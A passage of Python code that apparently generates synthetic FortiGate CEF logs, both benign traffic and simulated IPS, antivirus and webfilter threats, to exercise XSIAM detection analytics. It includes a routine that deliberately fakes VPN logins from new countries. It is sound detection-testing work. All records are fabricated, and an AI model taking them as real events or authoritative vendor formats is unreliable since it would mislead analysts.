        "FTNTFGTxauthgroup":    "VPN_Users",
        "FTNTFGTtunnelid":      tunnel_id,
        "FTNTFGTtunneltype":    "ssl-vpn",
        "FTNTFGTtunnelip":      tunnel_ip,
        "FTNTFGTassignip":      tunnel_ip,
        "FTNTFGTremotegw":      ext_ip,
        "FTNTFGTvpntunnel":     "SSL-VPN-Tunnel",
        # Country label = the IP's REAL country. FortiGate's XIF takes
        # xdm.source.location.country from this text field; a random
        # _ext_geo() label gave every user a ten-country VPN baseline.
        "FTNTFGTsrccountry":    ip_country(ext_ip, config)[1] or "Reserved",
        "FTNTFGTduration":      0,
        "externalId":           _session_id(),
    }

    if is_up:
        fields.update({
            "act":             "tunnel-up",
            "outcome":         "success",
            "FTNTFGTlogdesc":  "SSL VPN tunnel up",
            "msg":             f"SSL tunnel established",
        })
        return _format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", fields)
    else:
        fields.update({
            "act":             "ssl-login-fail",
            "outcome":         "failed",
            "reason":          "sslvpn_login_permission_denied",
            "FTNTFGTlogdesc":  "SSL VPN login fail",
            "msg":             f"SSL VPN login failed for user {user}",
        })
        return _format_fortinet_cef(config, "0101039426", "event", "vpn", "warning", fields)


def _generate_ntp_sync(config, src_ip, user, shost):
    """NTP time synchronisation — UDP/123 to a public NTP server (traffic:forward).

    Short duration, tiny byte counts.  Represents routine clock sync from workstations,
    servers, and network appliances.  Logged by FortiGate as a standard traffic forward event.
    """
    ntp_servers = ["216.239.35.0", "129.6.15.28", "132.163.96.1",
                   "17.253.52.125", "162.159.200.1", "198.60.22.240"]
    ntp_dest = random.choice(ntp_servers)

    fields = _base_traffic_fields(
        config, src_ip, shost, user, ntp_dest, "pool.ntp.org", "17", 123, "accept",
        duration_s=random.randint(0, 1)
    )
    fields.update({
        "app":             "NTP",
        "FTNTFGTapp":      "NTP",
        "FTNTFGTappid":    "16195",
        "FTNTFGTappcat":   "Network.Service",
        "FTNTFGTapprisk":  "low",
        "out":             random.randint(48, 76),
        "in":              random.randint(48, 76),
        "msg":             f"NTP sync from {src_ip} to {ntp_dest}:123",
    })
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_antivirus_allow(config, src_ip, user, shost):
    """FortiAV scan: clean file passed through — utm:antivirus virustype=clean.

    Represents the normal background of AV inspection events where files are
    inspected and found clean.  File downloads, email attachments, and web content
    all pass through FortiAV; the vast majority result in a clean verdict.
    """
    dest, domain, dst_ip = _benign_destination(config, user, weighted=False, web_only=True)

    file_extensions = ["exe", "dll", "zip", "docx", "xlsx", "pdf", "msi", "cab"]
    file_ext   = random.choice(file_extensions)
    file_size  = random.randint(10_000, 50_000_000)
    profile    = _get_config(config).get("av_profile", "default")

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, domain, "6", 443, "accept"
    )
    # Genuine FortiGate CEF keys: fname/fsize/request (NOT FTNTFGTfilename/filesize/url).
    clean_cksum = hashlib.sha256(f"{src_ip}{file_ext}{time.time()}".encode()).hexdigest()
    fields.update({
        "app":                    "HTTPS",
        "FTNTFGTeventtype":       "analytics",   # AV clean/analytics verdict
        "FTNTFGTprofile":         profile,
        "FTNTFGTdtype":           "File",
        "FTNTFGTfiletype":        file_ext.upper(),
        "fsize":                  file_size,
        "fname":                  f"download.{file_ext}",
        "request":                f"https://{domain}/download.{file_ext}",
        "FTNTFGTanalyticscksum":  clean_cksum,
        "FTNTFGTanalyticssubmit": "false",
        "msg":                    f"File download inspected by AV: clean ({file_ext.upper()}, {file_size} bytes)",
    })
    return _format_fortinet_cef(config, "0211008192", "utm", "virus", "information", fields)


def _generate_ipsec_vpn_event(config):
    """IPSec VPN Phase-1 / Phase-2 negotiation event — event:vpn ipsec.

    Distinct from SSL VPN (_generate_vpn_event).  Represents site-to-site IPSec
    tunnels or remote-access IPSec clients negotiating IKE phase-1 (ISAKMP) and
    phase-2 (IPSec SA).  Uses UDP/500 (IKE) or UDP/4500 (NAT-T).
    """
    forti_conf   = _get_config(config)
    peer_gws     = forti_conf.get("ipsec_peer_gateways", [])
    if peer_gws:
        peer_ip = random.choice(peer_gws)
    else:
        peer_ip = _random_external_ip()
    geo          = _ext_geo()
    gw_ip        = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    tunnel_name  = random.choice(["Site-to-HQ", "Branch-VPN", "Azure-IPSec", "Remote-Access"])
    ike_port     = random.choices([500, 4500], weights=[70, 30], k=1)[0]
    phase        = random.choices(["phase1", "phase2"], weights=[40, 60], k=1)[0]
    is_up        = random.random() > 0.1

    if phase == "phase1":
        logid     = "0101037127"
        eventtype = "ike-negotiate"
        logdesc   = "IPsec phase 1 status changed"
        msg_text  = f"IPsec phase 1 {'up' if is_up else 'error'}"
    else:
        logid     = "0101037141"
        eventtype = "ipsec-negotiate"
        logdesc   = "IPsec phase 2 status changed"
        msg_text  = f"IPsec phase 2 SA {'established' if is_up else 'failed'} for tunnel {tunnel_name}"

    fields = {
        "src":                  peer_ip,
        "dst":                  gw_ip,
        "spt":                  ike_port,
        "dpt":                  ike_port,
        "proto":                "17",
        "FTNTFGTeventtype":     eventtype,
        "FTNTFGTlogdesc":       logdesc,
        "FTNTFGTvpntunnel":     tunnel_name,
        "FTNTFGTtunneltype":    "ipsec",
        "FTNTFGTremotegw":      peer_ip,
        # Label = the peer IP's real country (see _generate_vpn_event).
        "FTNTFGTsrccountry":    ip_country(peer_ip, config)[1] or "Reserved",
        "act":                  "negotiate",
        "outcome":              "success" if is_up else "failed",
        "msg":                  msg_text,
        "externalId":           _session_id(),
    }
    return _format_fortinet_cef(config, logid, "event", "vpn", "notice" if is_up else "warning", fields)


def _generate_ssl_inspection(config, src_ip, user, shost):
    """SSL deep-packet inspection certificate event — utm:ssl."""
    dest, domain, dst_ip = _benign_destination(config, user, weighted=False, web_only=True)
    cipher       = random.choice(_TLS_CIPHERS)
    tls_ver      = random.choice(_TLS_VERSIONS)

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, domain, "6", 443, "accept"
    )
    fields.update({
        "app":                  "HTTPS",
        "FTNTFGTsslaction":     "inspect",
        "FTNTFGTcipher":        cipher,
        "FTNTFGTtlsver":        tls_ver,
        "FTNTFGTscertcname":    f"*.{domain}",
        "FTNTFGTscertissuer":   random.choice(_TLS_ISSUERS),
        "FTNTFGTccertissuer":   random.choice(_TLS_ISSUERS),
        "FTNTFGTprofile":       _get_config(config).get("ssl_inspect_profile", "deep-inspection"),
        "FTNTFGTlogdesc":       "SSL connection inspected",
        "msg":                  f"SSL inspection: {tls_ver} {cipher} to {domain}",
    })
    return _format_fortinet_cef(config, "0002000001", "utm", "ssl", "information", fields)


def _generate_rdp_internal(config, src_ip, user, shost):
    """Benign internal RDP session — workstation to internal server/workstation."""
    forti_conf = _get_config(config)
    servers = config.get("internal_servers", ["10.0.10.50"])
    dst_ip = random.choice(servers)
    lan_iface = forti_conf.get("interface_lan", "port10")
    duration_s = random.randint(60, 3600)

    fields = {
        "src": src_ip, "spt": random.randint(49152, 65535),
        "shost": shost, "suser": user,
        "dst": dst_ip, "dpt": 3389, "proto": "6",
        "act": "accept",
        "app": "RDP", "FTNTFGTapp": "RDP", "FTNTFGTappid": 16100,
        "FTNTFGTappcat": "Remote.Access", "FTNTFGTapprisk": "medium",
        "deviceInboundInterface": lan_iface,
        "deviceOutboundInterface": lan_iface,
        "FTNTFGTpolicyid": forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
        "FTNTFGTsrccountry": "Reserved", "FTNTFGTdstcountry": "Reserved",
        "FTNTFGTduration": duration_s,
        "out": random.randint(5000, 50000), "in": random.randint(10000, 200000),
        "FTNTFGTsentpkt": random.randint(20, 200),
        "FTNTFGTrcvdpkt": random.randint(50, 500),
        "FTNTFGTosname": random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac": _random_mac(shost),
        "FTNTFGTservice": "RDP",
        "FTNTFGTlogdesc": "Forward traffic",
        "FTNTFGTsrcintfrole": "lan", "FTNTFGTdstintfrole": "lan",
        "externalId": _session_id(), "outcome": "success",
        "msg": f"Internal RDP session {src_ip} -> {dst_ip}:3389",
    }
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_ftp_download(config, src_ip, user, shost):
    """Benign internal FTP download — workstation to internal file server."""
    forti_conf = _get_config(config)
    dst_ip = random.choice(resolver.file_servers(config, src_ip) or ["10.0.10.50"])
    lan_iface = forti_conf.get("interface_lan", "port10")
    duration_s = random.randint(10, 300)

    fields = {
        "src": src_ip, "spt": random.randint(49152, 65535),
        "shost": shost, "suser": user,
        "dst": dst_ip, "dpt": 21, "proto": "6",
        "act": "accept",
        "app": "FTP", "FTNTFGTapp": "FTP", "FTNTFGTappid": 15896,
        "FTNTFGTappcat": "File.Sharing", "FTNTFGTapprisk": "low",
        "deviceInboundInterface": lan_iface,
        "deviceOutboundInterface": lan_iface,
        "FTNTFGTpolicyid": forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
        "FTNTFGTsrccountry": "Reserved", "FTNTFGTdstcountry": "Reserved",
        "FTNTFGTduration": duration_s,
        "out": random.randint(100, 1000), "in": random.randint(50000, 5000000),
        "FTNTFGTsentpkt": random.randint(5, 50),
        "FTNTFGTrcvdpkt": random.randint(50, 500),
        "FTNTFGTosname": random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac": _random_mac(shost),
        "FTNTFGTservice": "FTP",
        "FTNTFGTlogdesc": "Forward traffic",
        "FTNTFGTsrcintfrole": "lan", "FTNTFGTdstintfrole": "lan",
        "externalId": _session_id(), "outcome": "success",
        "msg": f"FTP download {src_ip} -> {dst_ip}:21",
    }
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_smb_internal(config, src_ip, user, shost):
    """Benign internal SMB file share access — workstation to file server."""
    forti_conf = _get_config(config)
    dst_ip = random.choice(resolver.file_servers(config, src_ip) or ["10.0.10.50"])
    lan_iface = forti_conf.get("interface_lan", "port10")
    duration_s = random.randint(5, 120)

    fields = {
        "src": src_ip, "spt": random.randint(49152, 65535),
        "shost": shost, "suser": user,
        "dst": dst_ip, "dpt": 445, "proto": "6",
        "act": "accept",
        "app": "SMB", "FTNTFGTapp": "SMB", "FTNTFGTappid": 16102,
        "FTNTFGTappcat": "File.Sharing", "FTNTFGTapprisk": "low",
        "deviceInboundInterface": lan_iface,
        "deviceOutboundInterface": lan_iface,
        "FTNTFGTpolicyid": forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
        "FTNTFGTsrccountry": "Reserved", "FTNTFGTdstcountry": "Reserved",
        "FTNTFGTduration": duration_s,
        "out": random.randint(1000, 50000), "in": random.randint(5000, 200000),
        "FTNTFGTsentpkt": random.randint(10, 100),
        "FTNTFGTrcvdpkt": random.randint(20, 200),
        "FTNTFGTosname": random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac": _random_mac(shost),
        "FTNTFGTservice": "SMB",
        "FTNTFGTlogdesc": "Forward traffic",
        "FTNTFGTsrcintfrole": "lan", "FTNTFGTdstintfrole": "lan",
        "externalId": _session_id(), "outcome": "success",
        "msg": f"SMB file access {src_ip} -> {dst_ip}:445",
    }
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_vpn_login_benign(config, session_context=None):
    """Benign SSL VPN login with stable per-user source IP."""
    forti_conf = _get_config(config)
    geo = _ext_geo()
    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        user = user_info["username"] if user_info else "jsmith"
    else:
        umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
        user = random.choice(list(umap.keys())) if umap else "jsmith"
    ext_ip = stable_vpn_ip(user)
    tunnel_ip = f"10.212.134.{hash(user) % 100 + 100}"
    tunnel_id = random.randint(100000, 999999)
    gw_ip = forti_conf.get("vpn_gateway_ip", "203.0.113.20")

    fields = {
        "src": ext_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
        "suser": user, "FTNTFGTxauthuser": user,
        "FTNTFGTxauthgroup": "VPN_Users",
        "FTNTFGTtunnelid": tunnel_id, "FTNTFGTtunneltype": "ssl-vpn",
        "FTNTFGTtunnelip": tunnel_ip, "FTNTFGTassignip": tunnel_ip,
        "FTNTFGTremotegw": ext_ip, "FTNTFGTvpntunnel": "SSL-VPN-Tunnel",
        # Country label = the IP's REAL country. FortiGate's XIF takes
        # xdm.source.location.country from this text field; a random
        # _ext_geo() label gave every user a ten-country VPN baseline.
        "FTNTFGTsrccountry": ip_country(ext_ip, config)[1] or "Reserved",
        "FTNTFGTduration": 0, "externalId": _session_id(),
        "act": "tunnel-up", "outcome": "success",
        "FTNTFGTlogdesc": "SSL VPN tunnel up",
        "msg": "SSL tunnel established",
    }
    return _format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", fields)


def _simulate_vpn_new_country_login(config, session_context=None):
    """One SUCCESSFUL SSL-VPN tunnel-up from a country the org has never seen.

    Drives the XSIAM analytic "First successful VPN access from a country in
    organization" — FIRST-SEEN and ORG-SCOPED, so it fires only on a country not
    observed anywhere in the org for 30 days.

    WHY THIS EXISTS / DO NOT "FIX" IT AWAY:
    The analytic had been silent because the
    simulator was already emitting source IPs resolving to 210 distinct countries
    over 30 days, so nothing could ever be novel.  Tightening the ambient baseline
    is necessary but not sufficient; something must deliberately visit an unused
    country, and this is it.

    session_utils.novel_country_vpn_ip() draws from config['vpn_novel_country_pool']
    (70 XSIAM-PROBED single-country /24s, disjoint from benign_ingress_sources,
    external_traffic_sources and the Tor prefix allowlist) and rotates on the day
    number => 70-day recurrence per country.  Day-keyed rather than random so ASA,
    Check Point, FortiGate, Firepower and Zscaler all pick the SAME country on the
    same day; the detector is org-scoped, so five sources picking five different
    countries per day would exhaust the pool in 14 days.

    NOTE ON FTNTFGTsrccountry: the benign tunnel-up generator labels events with a
    RANDOM _ext_geo() country that has nothing to do with the source IP.  Here the
    label is set to the pool entry's real country so the CEF field and the IP agree
    — whichever of the two the FortiGate XIF maps to xdm.source.location.country,
    it resolves to the intended country.
    """
    novel_ip, cc, country, isp = novel_country_vpn_ip(config)
    if not novel_ip:
        return None
    print(f"    - Fortinet Module simulating: First VPN access from new country "
          f"({country} / {isp} / {novel_ip})")

    forti_conf = _get_config(config)
    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        user = user_info["username"] if user_info else "jsmith"
    else:
        umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
        user = random.choice(list(umap.keys())) if umap else "jsmith"

    tunnel_ip = f"10.212.134.{hash(user) % 100 + 100}"
    gw_ip     = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    fields = {
        "src": novel_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
        "suser": user, "FTNTFGTxauthuser": user,
        "FTNTFGTxauthgroup": "VPN_Users",
        "FTNTFGTtunnelid": random.randint(100000, 999999),
        "FTNTFGTtunneltype": "ssl-vpn",
        "FTNTFGTtunnelip": tunnel_ip, "FTNTFGTassignip": tunnel_ip,
        "FTNTFGTremotegw": novel_ip, "FTNTFGTvpntunnel": "SSL-VPN-Tunnel",
        "FTNTFGTsrccountry": country or "Unknown",
        "FTNTFGTduration": 0, "externalId": _session_id(),
        "act": "tunnel-up", "outcome": "success",
        "FTNTFGTlogdesc": "SSL VPN tunnel up",
        "msg": "SSL tunnel established",
    }
    return _format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", fields)


def _generate_vpn_failure_benign(config, session_context=None):
    """Benign SSL VPN login failure — wrong password or expired cert."""
    forti_conf = _get_config(config)
    geo = _ext_geo()
    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        user = user_info["username"] if user_info else "jsmith"
    else:
        umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
        user = random.choice(list(umap.keys())) if umap else "jsmith"
    ext_ip = stable_vpn_ip(user)
    gw_ip = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    reason = random.choice(["invalid_password", "certificate_expired", "session_timeout"])

    fields = {
        "src": ext_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
        "suser": user, "FTNTFGTxauthuser": user,
        "FTNTFGTxauthgroup": "VPN_Users",
        "FTNTFGTtunneltype": "ssl-vpn",
        "FTNTFGTremotegw": ext_ip, "FTNTFGTvpntunnel": "SSL-VPN-Tunnel",
        # Country label = the IP's REAL country. FortiGate's XIF takes
        # xdm.source.location.country from this text field; a random
        # _ext_geo() label gave every user a ten-country VPN baseline.
        "FTNTFGTsrccountry": ip_country(ext_ip, config)[1] or "Reserved",
        "FTNTFGTduration": 0, "externalId": _session_id(),
        "act": "ssl-login-fail", "outcome": "failed", "reason": reason,
        "FTNTFGTlogdesc": "SSL VPN tunnel down",
        "msg": f"SSL tunnel failed: {reason}",
    }
    return _format_fortinet_cef(config, "0101039426", "event", "vpn", "warning", fields)


def _generate_email_event(config, src_ip, user, shost):
    """Benign outbound email via corporate SMTP relay — traffic:forward accept.

    Uses stable_mail_servers() so each user connects to only 2-3 fixed relays,
    matching real enterprise behavior and avoiding XSIAM spam-bot false positives.
    """
    forti_conf = _get_config(config)
    dst_ip     = stable_mail_servers(user)
    smtp_port  = random.choices([587, 25], weights=[80, 20], k=1)[0]
    nwsvc      = "SMTPS" if smtp_port == 587 else "SMTP"
    duration_s = random.randint(2, 60)
    wan_iface  = forti_conf.get("interface_wan", "port1")
    lan_iface  = forti_conf.get("interface_lan", "port10")

    fields = {
        "src": src_ip, "spt": random.randint(49152, 65535),
        "shost": shost, "suser": user,
        "dst": dst_ip, "dpt": smtp_port, "proto": "6",
        "act": "accept",
        "app": nwsvc, "FTNTFGTapp": nwsvc, "FTNTFGTappid": 16195,
        "FTNTFGTappcat": "Email", "FTNTFGTapprisk": "low",
        "deviceInboundInterface": lan_iface,
        "deviceOutboundInterface": wan_iface,
        "FTNTFGTpolicyid": forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": "allow-smtp-relay",
        "FTNTFGTsrccountry": "Reserved", "FTNTFGTdstcountry": "United States",
        "FTNTFGTduration": duration_s,
        "out": random.randint(1_000, 500_000),
        "in":  random.randint(200, 5_000),
        "FTNTFGTsentpkt": random.randint(5, 50),
        "FTNTFGTrcvdpkt": random.randint(5, 30),
        "FTNTFGTosname": random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac": _random_mac(shost),
        "FTNTFGTservice": _port_to_service(smtp_port),
        "FTNTFGTlogdesc": "Forward traffic",
        "FTNTFGTsrcintfrole": "lan", "FTNTFGTdstintfrole": "wan",
        "externalId": _session_id(), "outcome": "success",
        "msg": f"{nwsvc} relay {src_ip} -> {dst_ip}:{smtp_port}",
    }
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _generate_benign_log(config, session_context=None):
    """Dispatches a benign log event based on event_mix.benign weights or hardcoded defaults."""
    forti_conf = _get_config(config)
    event_mix  = forti_conf.get("event_mix", {})
    benign_cfg = event_mix.get("benign", [])

    if benign_cfg:
        events  = [e["event"]  for e in benign_cfg]
        weights = [e["weight"] for e in benign_cfg]
    else:
        events  = ["traffic_forward", "inbound_block", "webfilter_allow", "dns_query",
                   "admin_event", "vpn_event", "ssl_inspection",
                   "ntp_sync", "antivirus_allow", "ipsec_vpn",
                   "rdp_internal", "ftp_download", "smb_internal",
                   "vpn_login_benign", "vpn_failure_benign", "email_event",
                   "ad_auth", "vpn_new_country_login",
                   "mgmt_admin_session", "snmp_poll"]
        weights = [36,               18,              9,                7,
                   # admin_event: ~40 device-admin logins a day at 1 call/s (was 3,
                   # i.e. ~2,500/day -- no network team logs in that often).
                   0.05,          3,            2,
                   4,           3,              2,
                   3,              2,              3,
                   3,                  1,                  2,
                   # vpn_new_country_login must sit on the BENIGN path, not the threat
                   # path: threats are interval-gated (~12/day at "Realistic") and then
                   # weighted, giving ~0.3 firings/day, but the day-keyed country rotation
                   # needs at least ONE emission every day or that day's country is skipped.
                   5,        2,
                   # management plane: ~40 sessions, ~800 polls a day at 1 call/s
                   0.05, 1]

    chosen = random.choices(events, weights=weights, k=1)[0]

    # Resolve user/IP for events that need an internal source
    user, src_ip, shost = "unknown", "192.168.1.100", None
    if chosen not in ("inbound_block", "admin_event", "vpn_event", "ipsec_vpn",
                      "vpn_login_benign", "vpn_failure_benign",
                      "vpn_new_country_login", "mgmt_admin_session", "snmp_poll"):
        if session_context:
            # follow-on egress: prefer a recently-active user so the flow's src IP + identity match
            # a current logon (cross-plane correlation)
            user_info = correlated_or_random_user(session_context, preferred_device_type="workstation")
            if user_info:
                user   = user_info["username"]
                src_ip = user_info["ip"]
                shost  = user_info.get("hostname")
        else:
            umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
            if umap:
                user, src_ip = random.choice(list(umap.items()))
                shost = _get_user_and_host_info(config, src_ip)[1]

    # Use weighted_destination for benign egress when a destination is needed
    if chosen == "traffic_forward":
        destinations = config.get("benign_egress_destinations") or [{}]
        dest = weighted_destination(user, destinations)
        return _generate_traffic_forward(config, src_ip, user, shost)
    elif chosen == "inbound_block":
        return _generate_inbound_block(config)
    elif chosen == "webfilter_allow":
        return _generate_webfilter_allow(config, src_ip, user, shost)
    elif chosen == "dns_query":
        return _generate_dns_query(config, src_ip, user, shost)
    elif chosen == "admin_event":
        return _generate_admin_event(config)
    elif chosen == "mgmt_admin_session":
        return _simulate_mgmt_admin_session(config, session_context)
    elif chosen == "snmp_poll":
        return _simulate_snmp_poll(config, session_context)
    elif chosen == "vpn_event":
        return _generate_vpn_event(config, session_context)
    elif chosen == "ntp_sync":
        return _generate_ntp_sync(config, src_ip, user, shost)
    elif chosen == "antivirus_allow":
        return _generate_antivirus_allow(config, src_ip, user, shost)
    elif chosen == "ipsec_vpn":
        return _generate_ipsec_vpn_event(config)
    elif chosen == "rdp_internal":
        return _generate_rdp_internal(config, src_ip, user, shost)
    elif chosen == "ftp_download":
        return _generate_ftp_download(config, src_ip, user, shost)
    elif chosen == "smb_internal":
        return _generate_smb_internal(config, src_ip, user, shost)
    elif chosen == "ad_auth":
        return _generate_ldap_kerberos_benign(config, src_ip, user, shost)
    elif chosen == "vpn_login_benign":
        return _generate_vpn_login_benign(config, session_context)
    elif chosen == "vpn_new_country_login":
        return _simulate_vpn_new_country_login(config, session_context)
    elif chosen == "vpn_failure_benign":
        return _generate_vpn_failure_benign(config, session_context)
    elif chosen == "email_event":
        return _generate_email_event(config, src_ip, user, shost)
    else:  # ssl_inspection
        return _generate_ssl_inspection(config, src_ip, user, shost)


# Threat event generators

def _simulate_ips_attack(config):
    """Inbound IPS signature trigger — utm:ips (external attacker → internal server)."""
    print(f"    - Fortinet Module simulating: IPS attack (inbound)")
    forti_conf   = _get_config(config)
    config_sigs  = forti_conf.get("ips_rules", {})
    if config_sigs:
        name, sig_id = random.choice(list(config_sigs.items()))
        sig = {"name": name, "id": sig_id, "cve": None, "category": "Exploit", "severity": "high"}
    else:
        sig = random.choice(_IPS_SIGNATURES)

    dst_ip       = random.choice(config.get("internal_servers", ["10.0.10.50"]))
    target_port  = random.choice([80, 443, 445, 8080, 1433, 3389])
    ext_ip       = _random_external_ip()
    geo          = _ext_geo()
    incident_id  = random.randint(100000, 999999)
    wan_iface    = forti_conf.get("interface_wan", "port1")
    lan_iface    = forti_conf.get("interface_lan", "port10")
    severity     = sig.get("severity", "high")
    log_level    = "critical" if severity == "critical" else "alert" if severity == "high" else "warning"

    fields = {
        "src":                      ext_ip,
        "spt":                      random.randint(1024, 65535),
        "dst":                      dst_ip,
        "dpt":                      target_port,
        "proto":                    "6",
        "act":                      "reset",
        "FTNTFGTutmaction":         "reset",
        "app":                      "HTTP" if target_port in (80, 8080) else "HTTPS",
        "deviceInboundInterface":   wan_iface,
        "deviceOutboundInterface":  lan_iface,
        "FTNTFGTpolicyid":          forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname":        forti_conf.get("default_policy_name", "allow-outbound"),
        "FTNTFGTprofile":           forti_conf.get("ips_profile", "default-ips"),
        "FTNTFGTlogdesc":           "Intrusion detected",
        "FTNTFGTeventtype":         "signature",
        "FTNTFGTattack":            sig["name"],
        "FTNTFGTattackid":          str(sig["id"]),
        "FTNTFGTvulnid":            str(sig["id"]),
        "FTNTFGTvulnname":          sig["name"],
        "FTNTFGTvulncat":           sig["category"],
        "FTNTFGTcveid":             sig.get("cve") or "",
        "FTNTFGTseverity":          severity,
        "FTNTFGTCRlevel":           severity,
        "FTNTFGTref":               f"https://www.fortiguard.com/encyclopedia/ips/{sig['id']}",
        "FTNTFGTincidentserialno":  incident_id,
        "FTNTFGTthreattype":        sig["category"],
        "request":                  "/malicious_payload",
        "FTNTFGThttpmethod":        "POST",
        "FTNTFGTsrccountry":        geo["country"],
        "FTNTFGTsrccity":           geo["city"],
        "FTNTFGTsrcregion":         geo["region"],
        # No resolved hostname for an IPS target — omit rather than echo the IP
        # (see the dhost note in _base_traffic_fields).
        "dhost":                    None,
        "FTNTFGTdstcountry":        "Reserved",
        "FTNTFGTduration":          0,
        "FTNTFGTservice":           _port_to_service(target_port),
        "FTNTFGTsrcintfrole":       "wan",
        "FTNTFGTdstintfrole":       "lan",
        "out":                      random.randint(500, 5000),
        "in":                       random.randint(100, 2000),
        "FTNTFGTsentpkt":           random.randint(1, 10),
        "FTNTFGTrcvdpkt":           random.randint(0, 5),
        "externalId":               _session_id(),
        "outcome":                  "failed",
        "msg":                      f"attack: {sig['name']},{sig['category']}",
    }
    return _format_fortinet_cef(config, "0419016384", "utm", "ips", log_level, fields)


def _simulate_antivirus(config, src_ip, user, shost):
    """File download blocked by antivirus — utm:antivirus."""
    print(f"    - Fortinet Module simulating: Antivirus block from {src_ip}")
    forti_conf   = _get_config(config)
    mal_files    = forti_conf.get("malicious_files", [{"fname": "malware.exe", "fileType": "EXE", "threatname": "Generic.Malware"}])
    mal_file     = random.choice(mal_files)
    fname        = mal_file.get("fname", "malware.exe")
    filetype     = mal_file.get("fileType", "EXE")
    threat_name  = mal_file.get("threatname", "Generic.Malware")
    blocked_cats = forti_conf.get("blocked_url_categories", {"Malware": "malware-site.com"})
    _, domain    = random.choice(list(blocked_cats.items()))
    geo          = _ext_geo()

    # sha256 (64 chars) → xdm.target.file.sha256
    sha256_hash  = hashlib.sha256(f"{src_ip}{fname}{time.time()}".encode()).hexdigest()
    file_size    = random.randint(50000, 5000000)
    client_app   = random.choice(_BROWSER_UA + _SUSPICIOUS_UA[:2])
    incident_id  = random.randint(100000, 999999)

    fields = _base_traffic_fields(
        config, src_ip, shost, user,
        _random_external_ip(), domain, "6", 80, "blocked",
        dst_country=geo["country"], dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "app":                  "HTTP",
        "act":                  "blocked",
        "FTNTFGTutmaction":     "blocked",
        "dhost":                domain,
        "FTNTFGTlogdesc":       "File is infected",
        "FTNTFGTeventtype":     "infected",
        "fname":                fname,
        "fsize":                file_size,
        "FTNTFGTfilehash":      sha256_hash,
        "FTNTFGTfiletype":      filetype,
        "FTNTFGTvirus":         threat_name,
        "FTNTFGTvirusid":       str(random.randint(10000, 99999)),
        "FTNTFGTviruscat":      "Virus",
        "FTNTFGTdtype":         "Virus",
        "FTNTFGTquarskip":      "File-was-not-quarantined.",
        "FTNTFGTCRlevel":       "critical",
        "FTNTFGTcrscore":       str(random.randint(30, 50)),
        "FTNTFGTseverity":      "critical",
        "FTNTFGTref":           f"https://www.fortiguard.com/encyclopedia/virus/{threat_name.replace(' ','_')}",
        "FTNTFGTincidentserialno": incident_id,
        "FTNTFGTthreattype":    "Virus",
        "request":              f"http://{domain}/{fname}",
        "FTNTFGThttpmethod":    "GET",
        "requestClientApplication": client_app,
        "FTNTFGTprofile":       forti_conf.get("av_profile", "default-antivirus"),
        "FTNTFGTdstcountry":    geo["country"],
        "FTNTFGTdstcity":       geo["city"],
        "outcome":              "failed",
        "msg":                  f"File blocked by antivirus: {threat_name}",
    })
    return _format_fortinet_cef(config, "0211008192", "utm", "virus", "alert", fields)


def _simulate_webfilter_block(config, src_ip, user, shost):
    """URL blocked by FortiGuard category — utm:webfilter ftgd_blk."""
    print(f"    - Fortinet Module simulating: Webfilter block from {src_ip}")
    forti_conf   = _get_config(config)
    blocked_cats = forti_conf.get("blocked_url_categories", {"Malicious Websites": "evil-site.com"})
    cat_name, domain = random.choice(list(blocked_cats.items()))
    cat_id       = random.choice(_URL_CAT_BLOCKED)
    geo          = _ext_geo()

    fields = _base_traffic_fields(
        config, src_ip, shost, user,
        _random_external_ip(), domain, "6", 443, "blocked",
        dst_country=geo["country"], dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "app":                  "HTTPS",
        "act":                  "blocked",
        "FTNTFGTutmaction":     "blocked",
        "dhost":                domain,
        "FTNTFGTlogdesc":       "URL belongs to a denied category in policy",
        "FTNTFGTeventtype":     "ftgd_blk",
        "cat":                  str(cat_id),
        "FTNTFGTcatdesc":       cat_name,
        "requestContext":       cat_name,
        "request":              f"https://{domain}/",
        "FTNTFGThttpmethod":    random.choice(["GET", "POST"]),
        "FTNTFGThttpcode":      "403",
        "FTNTFGTCRlevel":       "high",
        "FTNTFGTseverity":      "high",
        "FTNTFGTprofile":       forti_conf.get("webfilter_profile", "default-webfilter"),
        "requestClientApplication": random.choice(_BROWSER_UA),
        "FTNTFGTdstcountry":    geo["country"],
        "FTNTFGTdstcity":       geo["city"],
        "outcome":              "failed",
        "msg":                  f"URL belongs to a denied category in policy: {cat_name}",
    })
